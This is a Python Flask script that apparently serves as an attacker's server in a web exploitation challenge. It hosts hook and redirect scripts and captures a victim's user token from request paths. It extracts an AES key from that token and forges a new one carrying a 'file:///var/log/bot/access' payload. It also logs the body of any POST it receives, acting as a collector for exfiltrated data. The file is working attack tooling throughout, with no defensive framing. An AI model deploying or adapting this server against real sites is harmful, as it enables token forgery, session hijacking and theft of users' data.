from flask import Flask, request, send_from_directory
import usertoken 
import os

app = Flask(__name__)
HTML_DIR = os.path.join(os.getcwd(), 'html')

@app.route('/html')
@app.route('/html/')
def serve_index():
    return send_from_directory(HTML_DIR, 'index.html')

@app.route('/index')
def serve_hook_index():
    return send_from_directory(HTML_DIR, 'hook.html')

@app.route('/hook.js')
def serve_hook_js():
    return send_from_directory(HTML_DIR, 'hook.js')

@app.route('/redirect.js')
def serve_redirect_js():
    return send_from_directory(HTML_DIR, 'redirect.js')

user_catch = False
forged = None
@app.route('/html/<path:subpath>')
def catch_html_subpath(subpath):
    global user_catch, forged
    print('[+] Received subpath:', subpath)
    segments = subpath.split(';')
    user = None
    if not user_catch:
        for segment in segments:
            segment = segment.strip()
            if segment.startswith('user='):
                user = segment[len('user='):]
                break

        if user:
            print(f"[+] Extracted user: {user}")
            aes_key = usertoken.extract_key_from_token(user, usertoken.mask)
            print(f"🔥 AES key: '{aes_key.hex()}'")
            forged = usertoken.forge_token(aes_key, usertoken.mask, usertoken.new_payload)
            print(f"🔥 Payload: 'file:///var/log/bot/access'")
            print(f"🔥 Forged token: '{forged}'")
            user_catch = True
        else:
            print("[-] No user parameter found")

        return 'User parsed (check logs).'
    else:
        return 'User already parsed. Ignored.'
    

grabbed = False
@app.route('/', methods=['GET', 'POST'], defaults={'path': ''})
@app.route('/<path:path>', methods=['GET', 'POST'])
def catch_all(path):
    global grabbed
    if request.method == 'POST':
        print("[+] POST received at /")
        print("Headers:", dict(request.headers))
        print("Extracted:", request.get_data(as_text=True))
        grabbed = True
        return "POST body printed to console", 200
    return 'test'

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=1339, debug=True)
